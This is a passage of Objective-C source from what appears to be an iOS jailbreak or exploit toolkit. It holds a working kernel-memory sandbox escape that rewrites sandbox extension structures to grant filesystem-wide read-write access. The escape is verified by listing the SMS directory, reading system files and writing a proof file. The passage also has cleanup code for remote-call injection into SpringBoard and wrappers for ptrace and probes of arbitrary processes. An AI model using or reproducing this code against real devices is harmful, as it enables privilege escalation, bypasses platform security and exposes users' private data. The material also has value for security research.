            !RCRead64(targetThread + RCThreadMachineFlagsOffset, &machineFlagsReadback, &operationError, @"target machine flags restore readback") || machineFlagsReadback != restoredMachineFlags) {
            if (!operationError) operationError = RCError(170, @"target machine flags did not restore");
            goto cleanup;
        }
        targetNoPtrauthEnabled = NO;
        actionsMayBeInstalled = NO;
    }
    if (!overlayPassed) {
        if (!operationError) operationError = RCError(167, @"RemoteCall overlay/sbx hook failed");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO PASS function=remote-call pid=%d thread=0x%016llx restore=state,fields,task-guard,machine-flags handler=cleared", observedPID, targetThread);
    success = YES;
cleanup:
    if (gRCDuoWorkerIO.postWakeScript && !postWakeRestored) {
        NSError* restoreError = nil;
        if (RCDuoWorkerIOTRORestore(&gRCDuoWorkerIO, &restoreError)) {
            postWakeRestored = YES;
            injectionPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    // After AST issue, only a received exception provides a safe recovery state.
    if (injectionPatched && !pendingActive) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger, @"RC DUO CLEANUP target_quarantined=1 reason=not-parked ast_armed=1 reboot_required=1");
    }
    if (!injectionPatched && guardFieldsPatched && (pendingActive || !actionsMayBeInstalled)) {
        BOOL fieldsRestored = RCWrite64(machInfoAddress, originalMachInfo, NULL, @"cleanup mach_exc info") && RCWrite64(codeAddress, originalCode, NULL, @"cleanup mach_exc code");
        if (fieldsRestored) guardFieldsPatched = NO;
    }
    BOOL firstGuardPending = pendingActive && pending.exception == EXC_GUARD;
    if (!injectionPatched && guardPatched && (pendingActive || !actionsMayBeInstalled) && !firstGuardPending) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL, @"cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger, @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    // Retain the process and port if SpringBoard may still reference the action.
    if (actionsMayBeInstalled) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger, @"RC DUO CLEANUP target_handler_retained=1 reason=threads-ro-rotated reboot_required=1");
    }
    if (!success && pendingActive) {
        NSError* replyError = nil;
        const RCDuoThreadState* failureState = targetNoPtrauthEnabled && (originalState.flags & RCArmThreadState64NoPtrauth) ? &originalState : &pending.state;
        if (!RCPrepareCrossProcessExceptionReply(targetThread, targetOriginalOptions, @"failure", &replyError) || !RCReplyException(&pending, failureState, &replyError, @"failure restore")) {
            RCLog(logger, @"RC DUO CLEANUP reply_failed=%@", replyError.localizedDescription ?: @"unknown");
        } else {
            pendingActive = NO;
        }
    }
    if (!injectionPatched && guardPatched && !pendingActive) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL, @"post-reply cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger, @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    BOOL helperReleaseSafe = postTargetQuiesced;
    if (!pendingActive && !helperReleaseSafe && MACH_PORT_VALID(dummyThreadMach)) {
        helperReleaseSafe = RCQuiesceTransport(180000, NULL, @"cleanup-helpers");
    }
    if (MACH_PORT_VALID(dummyThreadMach)) {
        if (dummyMutexSafe && helperReleaseSafe) {
            thread_terminate(dummyThreadMach);
            mach_port_deallocate(mach_task_self(), dummyThreadMach);
        } else {
            gRCDuoWorkerIOQuarantined = YES;
            RCLog(logger, @"RC DUO CLEANUP dummy_quarantined=1 reason=mutex-or-unload-unproven reboot_required=1");
        }
    }
    if (!actionsMayBeInstalled) RCDestroyPort(exceptionPort);
    if (!success && error) {
        *error = operationError ?: RCError(99, @"RemoteCall failed");
    }
    if (!success) {
        RCLog(logger, @"RC DUO FAIL error=%@", operationError.localizedDescription ?: @"unknown");
    }
    return success;
}


// Pure-KRW sandbox extension patch (CrazyMind90 technique). Strictly guarded
// pointer validation + safe aligned string reads so no bad kernel VA is ever
// passed to socket copyio. Restores all modified words afterwards.
static void SBKLog(krw_log_block_t logger, NSString* fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString* s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    syslog(LOG_ALERT, "SBK %s", s.UTF8String);
    if (logger) logger(s);
}

static BOOL SBKIsZonePtrRaw(uint64_t raw, uint64_t* accOut) {
    if (!raw) return NO;
    // Tag byte / PAC above bit 38 is stripped by RCDemoPointerForAccess.
    uint64_t acc = RCDemoPointerForAccess(raw);
    if ((acc & 7) != 0) return NO;
    if (acc < 0xffffffdc00000000ULL || acc > 0xffffffe600000000ULL) return NO;
    if (accOut) *accOut = acc;
    return YES;
}

// Read an 8-aligned byte range via aligned qwords (caller guarantees within struct).
static BOOL SBKReadLocal(uint64_t kaddr, void* buf, size_t len) {
    if (!len) return YES;
    uint64_t base = kaddr & ~7ULL;
    size_t pre = (size_t)(kaddr - base);
    uint8_t* dst = (uint8_t*)buf;
    uint64_t q = 0;
    if (krw_kreadbuf(base, &q, 8) != KRWStatusOK) return NO;
    size_t take0 = MIN((size_t)8 - pre, len);
    memcpy(dst, ((uint8_t*)&q) + pre, take0);
    size_t done = take0;
    while (done < len) {
        uint64_t addr = base + done;
        if (krw_kreadbuf(addr, &q, 8) != KRWStatusOK) return NO;
        size_t t = MIN((size_t)8, len - done);
        memcpy(dst + done, &q, t);
        done += t;
    }
    return YES;
}

// Cleaner exact string reader from aligned base
static BOOL SBKReadCString(uint64_t rawPtr, char* out, size_t outCap, size_t* outLen) {
    uint64_t acc = 0;
    if (!SBKIsZonePtrRaw(rawPtr, &acc) || outCap < 16) return NO;
    uint8_t raw[256] = {0};
    uint64_t aligned = acc & ~7ULL;
    size_t offsetInBuf = (size_t)(acc - aligned);
    for (unsigned i = 0; i < sizeof(raw); i += 8) {
        uint64_t q = 0;
        if (krw_kreadbuf(aligned + i, &q, 8) != KRWStatusOK) return NO;
        memcpy(raw + i, &q, 8);
        // Check NUL within bytes from offsetInBuf up to i+8
        for (size_t k = (i < offsetInBuf ? offsetInBuf : i); k < i + 8; ++k) {
            if (raw[k] == 0) {
                size_t sl = k - offsetInBuf;
                memcpy(out, raw + offsetInBuf, sl);
                out[sl] = 0;
                if (outLen) *outLen = sl;
                return YES;
            }
        }
    }
    return NO;
}

static BOOL SBKValidClassName(const char* s, size_t n) {
    if (n < 10 || n >= 120 || strncmp(s, "com.apple.", 10) != 0) return NO;
    for (size_t i = 0; i < n; ++i) {
        unsigned char c = (unsigned char)s[i];
        if (c < 0x20 || c > 0x7e) return NO;
    }
    return YES;
}

typedef struct {
    uint64_t raw, acc;
} SBKNodeInfo;

// Walk type_buckets[0..8] of verified esAcc. Returns container node raw pointer if found.
static uint64_t SBKWalkBucketsFindNode(uint64_t esAcc, krw_log_block_t logger, BOOL verboseLog, uint64_t* outBucketRaw, int* outBucketIdx) {
    uint8_t bucketsRaw[72] = {0};
    if (!SBKReadLocal(esAcc, bucketsRaw, sizeof(bucketsRaw))) return 0;
    for (int bi = 0; bi < 9; ++bi) {
        uint64_t nRaw = 0, nAcc = 0;
        memcpy(&nRaw, bucketsRaw + bi * 8, 8);
        if (!SBKIsZonePtrRaw(nRaw, &nAcc)) continue;
        for (int hop = 0; hop < 32; ++hop) {
            uint8_t nh[24] = {0};
            if (!SBKReadLocal(nAcc, nh, sizeof(nh))) break;
            uint64_t nextRaw = 0, extHeadRaw = 0, clsRaw = 0;
            memcpy(&nextRaw, nh, 8);
            memcpy(&extHeadRaw, nh + 8, 8);
            memcpy(&clsRaw, nh + 16, 8);
            char cname[128] = {0};
            size_t cnLen = 0;
            if (clsRaw && SBKReadCString(clsRaw, cname, sizeof(cname), &cnLen) && SBKValidClassName(cname, cnLen)) {
                if (verboseLog) SBKLog(logger, @"bucket[%d] node=0x%llx class=%s extHead=0x%llx", bi, (unsigned long long)nAcc, cname, (unsigned long long)extHeadRaw);
                if (strcmp(cname, "com.apple.sandbox.container") == 0) {
                    if (outBucketRaw) *outBucketRaw = nRaw;
                    if (outBucketIdx) *outBucketIdx = bi;
                    return nRaw;
                }
            }
            uint64_t nextAcc = 0;
            if (!nextRaw || !SBKIsZonePtrRaw(nextRaw, &nextAcc) || nextAcc == nAcc) break;
            nAcc = nextAcc;
            nRaw = nextRaw;
        }
    }
    return 0;
}

BOOL krw_duo_patch_sbx_krw(krw_log_block_t logger, NSError** error) {
    typedef int (*SBCheckFn)(pid_t, const char*, int, ...);
    SBCheckFn sbCheckFn = (SBCheckFn)dlsym(RTLD_DEFAULT, "sandbox_check");

    uint64_t selfProc = 0;
    if (!RCDemoResolveProcByPID(getpid(), &selfProc) || !selfProc) return RCFail(error, 301, @"could not resolve self proc");

    uint64_t procRORaw = 0, procRO = 0;
    if (krw_kreadbuf(selfProc + 0x18, &procRORaw, 8) != KRWStatusOK || !SBKIsZonePtrRaw(procRORaw, &procRO)) {
        return RCFail(error, 302, @"proc_ro not zone ptr");
    }

    // Verified on A14 24B156: proc_ro+0x30 -> ucred, ucred+0x78 -> label (PAC data ptr),
    // label+0x10 -> sandbox_label, sandbox_label+0x10 -> extension_set.
    uint64_t ucredRaw = 0, ucredAcc = 0;
    if (krw_kreadbuf(procRO + 0x30, &ucredRaw, 8) != KRWStatusOK || !SBKIsZonePtrRaw(ucredRaw, &ucredAcc))
        return RCFail(error, 303, @"ucred pointer at proc_ro+0x30 invalid");

    uint64_t labelRaw = 0, labelAcc = 0, sbxRaw = 0, sbxAcc = 0, esRaw = 0, esAcc = 0;
    if (krw_kreadbuf(ucredAcc + 0x78, &labelRaw, 8) != KRWStatusOK || !SBKIsZonePtrRaw(labelRaw, &labelAcc))
        return RCFail(error, 304, @"cr_label pointer invalid");
    if (krw_kreadbuf(labelAcc + 0x10, &sbxRaw, 8) != KRWStatusOK || !SBKIsZonePtrRaw(sbxRaw, &sbxAcc))
        return RCFail(error, 304, @"sandbox label pointer invalid");
    if (krw_kreadbuf(sbxAcc + 0x10, &esRaw, 8) != KRWStatusOK || !SBKIsZonePtrRaw(esRaw, &esAcc))
        return RCFail(error, 304, @"extension_set pointer invalid");
    SBKLog(logger, @"CHAIN label=0x%llx sbx=0x%llx es=0x%llx", (unsigned long long)labelAcc, (unsigned long long)sbxAcc, (unsigned long long)esAcc);

    uint64_t contBucketRaw = 0;
    int bIdx = -1;
    uint64_t contNodeRaw = SBKWalkBucketsFindNode(esAcc, logger, YES, &contBucketRaw, &bIdx);
    if (!contNodeRaw) return RCFail(error, 305, @"container node not found in our extension_set");
    uint64_t contNodeAcc = RCDemoPointerForAccess(contNodeRaw);
    SBKLog(logger, @"CONTAINER node=0x%llx bucket=%d", (unsigned long long)contNodeAcc, bIdx);

    uint8_t nodeHdr[24] = {0};
    if (!SBKReadLocal(contNodeAcc, nodeHdr, sizeof(nodeHdr))) return RCFail(error, 306, @"node read failed");
    uint64_t extRaw = 0, extAcc = 0;
    memcpy(&extRaw, nodeHdr + 8, 8);
    if (!SBKIsZonePtrRaw(extRaw, &extAcc)) return RCFail(error, 306, @"container extension head not zone ptr");

    uint8_t extBuf[0x60] = {0};
    if (!SBKReadLocal(extAcc, extBuf, sizeof(extBuf))) return RCFail(error, 307, @"extension read failed");

    uint64_t dataPtrRaw = 0, dataPtrAcc = 0, pathLenOff = 0;
    char pathStr[256] = {0};
    for (int doff = 0x38; doff <= 0x50; doff += 8) {
        uint64_t dRaw = 0, plen = 0, da = 0;
        memcpy(&dRaw, extBuf + doff, 8);
        memcpy(&plen, extBuf + doff + 8, 8);
        if (!SBKIsZonePtrRaw(dRaw, &da)) continue;
        char ps[256] = {0};
        size_t sl = 0;
        if (SBKReadCString(dRaw, ps, sizeof(ps), &sl) && sl >= 10 && ps[0] == '/' && sl == plen) {
            dataPtrRaw = dRaw; dataPtrAcc = da; pathLenOff = (uint64_t)(doff + 8);
            memcpy(pathStr, ps, sizeof(pathStr));
            break;
        }
    }
    if (!dataPtrAcc) return RCFail(error, 308, @"data_ptr / path_len not found");
    SBKLog(logger, @"EXT data_ptr_off=0x%llx path_len_off=0x%llx path=%s", (unsigned long long)(pathLenOff - 8), (unsigned long long)pathLenOff, pathStr);

    struct stat stPath = {0};
    stat(pathStr, &stPath);
    uint64_t stInoOff = pathLenOff + 16;
    uint64_t candIno = 0;
    memcpy(&candIno, extBuf + stInoOff, 8);
    if (stPath.st_ino && candIno != (uint64_t)stPath.st_ino) {
        for (int io = (int)pathLenOff + 8; io <= (int)pathLenOff + 24; io += 4) {
            uint64_t v = 0;
            memcpy(&v, extBuf + io, 8);
            if (v == (uint64_t)stPath.st_ino) { stInoOff = (uint64_t)io; break; }
        }
    }
    SBKLog(logger, @"EXT path_len_off=0x%llx st_ino_off=0x%llx st_ino_verified=%d",
           (unsigned long long)pathLenOff, (unsigned long long)stInoOff, (uint64_t)stPath.st_ino != 0 && ({ uint64_t iv=0; memcpy(&iv, extBuf + stInoOff, 8); iv == (uint64_t)stPath.st_ino; }));

    // Baseline BEFORE patch
    DIR* bd = opendir("/private/var/mobile/Library");
    BOOL baselineVarOpen = bd != NULL;
    if (bd) closedir(bd);
    int baselineSbRead = sbCheckFn ? sbCheckFn(getpid(), "file-read-data", 1, "/private/var") : -1;
    SBKLog(logger, @"BASELINE opendir(/private/var/mobile/Library)=%s sandbox_check(read /private/var)=%d",
           baselineVarOpen ? "ALLOWED" : "DENIED", baselineSbRead);

    // Back up all words we touch
    uint64_t origPathQ[5] = {0};
    for (int k = 0; k < 5; ++k) krw_kreadbuf(dataPtrAcc + k * 8, &origPathQ[k], 8);
    uint64_t origClsRaw = 0, origPlenRaw = 0, origMetaRaw = 0, origInoRaw = 0, origBucket0Raw = 0;
    krw_kreadbuf(contNodeAcc + 0x10, &origClsRaw, 8);
    krw_kreadbuf(extAcc + pathLenOff, &origPlenRaw, 8);
    krw_kreadbuf(extAcc + pathLenOff + 8, &origMetaRaw, 8);
    krw_kreadbuf(extAcc + stInoOff, &origInoRaw, 8);
    krw_kreadbuf(esAcc + 0, &origBucket0Raw, 8);

    struct stat stRoot = {0};
    stat("/", &stRoot);

    uint8_t patchPath[40] = {0};
    patchPath[0] = '/';
    patchPath[1] = '\0';
    memcpy(patchPath + 2, "com.apple.app-sandbox.read-write", 33);
    uint64_t patchQ[5] = {0};
    memcpy(patchQ, patchPath, sizeof(patchQ));

    // Keep original tag bits if needed; both class_name and data_ptr are plain kalloc pointers
    uint64_t newClsRaw = dataPtrRaw + 2;
    if ((dataPtrRaw & 0xff00000000000000ULL) != (origClsRaw & 0xff00000000000000ULL)) {
        newClsRaw = (origClsRaw & 0xff00000000000000ULL) | (dataPtrAcc + 2);
    }
    uint64_t metaVal = (origMetaRaw & 0xffffffff0000ffffULL) | 1ULL | (2ULL << 8);
    metaVal = (metaVal & 0x00000000ffffffffULL) | ((uint64_t)(uint32_t)stRoot.st_dev << 32);

    BOOL writeOk = YES;
    writeOk = writeOk && (krw_kwrite64(dataPtrAcc + 0, patchQ[0]) == KRWStatusOK);
    writeOk = writeOk && (krw_kwrite64(dataPtrAcc + 8, patchQ[1]) == KRWStatusOK);
    writeOk = writeOk && (krw_kwrite64(dataPtrAcc + 16, patchQ[2]) == KRWStatusOK);
    writeOk = writeOk && (krw_kwrite64(dataPtrAcc + 24, patchQ[3]) == KRWStatusOK);
    writeOk = writeOk && (krw_kwrite64(dataPtrAcc + 32, patchQ[4]) == KRWStatusOK);
    writeOk = writeOk && (krw_kwrite64(contNodeAcc + 0x10, newClsRaw) == KRWStatusOK);
    writeOk = writeOk && (krw_kwrite64(extAcc + pathLenOff, 1) == KRWStatusOK);
    writeOk = writeOk && (krw_kwrite64(extAcc + pathLenOff + 8, metaVal) == KRWStatusOK);
    writeOk = writeOk && (krw_kwrite64(extAcc + stInoOff, (uint64_t)stRoot.st_ino) == KRWStatusOK);
    // Put node into DJB2 bucket 0 for "com.apple.app-sandbox.read-write"
    writeOk = writeOk && (krw_kwrite64(esAcc + 0, contNodeRaw) == KRWStatusOK);
    SBKLog(logger, @"PATCH applied writeOk=%d", writeOk);

    NSMutableString* report = [NSMutableString stringWithFormat:@"SBX-KRW pure kernel memory patch\nwrites_ok=%d\n", writeOk];
    int sbReadAfter = sbCheckFn ? sbCheckFn(getpid(), "file-read-data", 1, "/private/var") : -1;
    int sbWriteAfter = sbCheckFn ? sbCheckFn(getpid(), "file-write-data", 1, "/private/var") : -1;
    SBKLog(logger, @"AFTER sandbox_check(read /private/var)=%d write=%d", sbReadAfter, sbWriteAfter);

    const char* testDirs[] = {"/private/var", "/private/var/mobile/Library", "/private/var/mobile/Library/SMS", "/private/var/db"};
    int dirsOpened = 0;
    for (int i = 0; i < 4; ++i) {
        DIR* d = opendir(testDirs[i]);
        if (d) {
            dirsOpened++;
            NSMutableString* names = [NSMutableString string];
            int cnt = 0;
            struct dirent* ent = NULL;
            while ((ent = readdir(d)) != NULL && cnt < 10) {
                if (ent->d_name[0] == '.') continue;
                if (cnt < 8) [names appendFormat:@"%s, ", ent->d_name];
                cnt++;
            }
            closedir(d);
            SBKLog(logger, @"DIR %s OK sample=%d names=[%s]", testDirs[i], cnt, names.UTF8String);
            [report appendFormat:@"DIR %s: OK names=[%s]\n", testDirs[i], names.UTF8String];
        } else {
            int e = errno;
            SBKLog(logger, @"DIR %s FAIL errno=%d (%s)", testDirs[i], e, strerror(e));
            [report appendFormat:@"DIR %s: FAIL errno=%d\n", testDirs[i], e];
        }
    }

    int fd = open("/private/etc/hosts", O_RDONLY);
    if (fd >= 0) {
        char fb[128] = {0};
        ssize_t r = read(fd, fb, 120);
        close(fd);
        SBKLog(logger, @"FILE READ /private/etc/hosts OK bytes=%lld", (long long)r);
        [report appendFormat:@"READ /private/etc/hosts OK (%lld bytes)\n", (long long)r];
    } else {
        SBKLog(logger, @"FILE READ /private/etc/hosts FAIL errno=%d", errno);
    }

    int writeProof = 0;
    const char* wp = "/private/var/mobile/Library/Terminus_sbx_rw_proof.tmp";
    int wfd = open(wp, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (wfd >= 0) {
        ssize_t w = write(wfd, "krw sandbox escape\n", 18);
        close(wfd);
        unlink(wp);
        writeProof = (w > 0) ? 1 : 0;
        SBKLog(logger, @"WRITE %s OK bytes=%lld (unlinked)", wp, (long long)w);
        [report appendString:@"WRITE /private/var/mobile/Library: OK\n"];
    } else {
        SBKLog(logger, @"WRITE %s FAIL errno=%d (%s)", wp, errno, strerror(errno));
        [report appendFormat:@"WRITE /private/var/mobile/Library: FAIL errno=%d\n", errno];
    }

    // Restore original kernel state
    BOOL restoreOk = YES;
    restoreOk = restoreOk && (krw_kwrite64(dataPtrAcc + 0, origPathQ[0]) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(dataPtrAcc + 8, origPathQ[1]) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(dataPtrAcc + 16, origPathQ[2]) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(dataPtrAcc + 24, origPathQ[3]) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(dataPtrAcc + 32, origPathQ[4]) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(contNodeAcc + 0x10, origClsRaw) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(extAcc + pathLenOff, origPlenRaw) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(extAcc + pathLenOff + 8, origMetaRaw) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(extAcc + stInoOff, origInoRaw) == KRWStatusOK);
    restoreOk = restoreOk && (krw_kwrite64(esAcc + 0, origBucket0Raw) == KRWStatusOK);
    SBKLog(logger, @"RESTORE ok=%d", restoreOk);

    int sbReadRestored = sbCheckFn ? sbCheckFn(getpid(), "file-read-data", 1, "/private/var") : -1;
    SBKLog(logger, @"POST-RESTORE sandbox_check(read /private/var)=%d (baseline %d)", sbReadRestored, baselineSbRead);

    NSString* docPath = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    if (docPath) [[report copy] writeToFile:[docPath stringByAppendingPathComponent:@"sbx_krw_proof.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];

    BOOL passed = writeOk && restoreOk && (dirsOpened > 0 || writeProof) && !baselineVarOpen;
    if (!passed) return RCFail(error, 309, [NSString stringWithFormat:@"SBX-KRW incomplete writeOk=%d dirs=%d writeProof=%d baselineOpen=%d", writeOk, dirsOpened, writeProof, baselineVarOpen]);
    SBKLog(logger, @"PURE KRW SANDBOX ESCAPE VERIFIED");
    return YES;
}

static BOOL RCDuoRunOneTarget(const char* targetName, BOOL runOverlay, BOOL runSbx, krw_log_block_t logger, NSError** error) {
    if (gRCDuoWorkerIO.state || !RCDuoWorkerIOConnect(&gRCDuoWorkerIO, error)) return NO;
    BOOL passed = RCRunDuoSession(targetName, runOverlay, runSbx, logger, error);
    if (!gRCDuoWorkerIOQuarantined) {
        if (krw_transport_quiesce(180000) == KRWStatusOK) RCDuoWorkerIOClose(&gRCDuoWorkerIO);
        if (gRCDuoWorkerIO.state) {
            gRCDuoWorkerIOQuarantined = YES;
            if (error && !*error) *error = RCError(171, @"RemoteCall worker cleanup failed; reboot required");
            passed = NO;
        }
    }
    return passed;
}

BOOL krw_duo_remote_call(krw_log_block_t logger, NSError** error) {
    return RCDuoRunOneTarget("SpringBoard", YES, NO, logger, error);
}

BOOL krw_duo_sbx_escape(krw_log_block_t logger, NSError** error) {
    return RCDuoRunOneTarget("SpringBoard", NO, YES, logger, error);
}

BOOL krw_duo_springboard_ptrace_helper(int targetPid, const char* exePath, const char* outPath, krw_log_block_t logger, NSError** error) {
    if (!targetPid || targetPid < 2 || !exePath || !outPath) return NO;
    gRCHelperTargetPid = targetPid;
    strlcpy(gRCHelperExePath, exePath, sizeof(gRCHelperExePath));
    strlcpy(gRCHelperOutPath, outPath, sizeof(gRCHelperOutPath));
    gRCRunPtraceHelperMode = YES;
    BOOL ok = RCDuoRunOneTarget("SpringBoard", NO, NO, logger, error);
    gRCRunPtraceHelperMode = NO;
    return ok;
}

BOOL krw_duo_custom_probe_for_name(const char* name, krw_log_block_t logger, NSError** error) {
    if (!name || !*name) return NO;
    gRCCustomProbeMode = 1;
    BOOL ok = RCDuoRunOneTarget(name, NO, NO, logger, error);
    gRCCustomProbeMode = 0;
    return ok;
}

BOOL krw_duo_springboard_custom_probe(krw_log_block_t logger, NSError** error) {
    gRCCustomProbeMode = 2;
    BOOL ok = RCDuoRunOneTarget("SpringBoard", NO, NO, logger, error);
    gRCCustomProbeMode = 0;
    return ok;
}
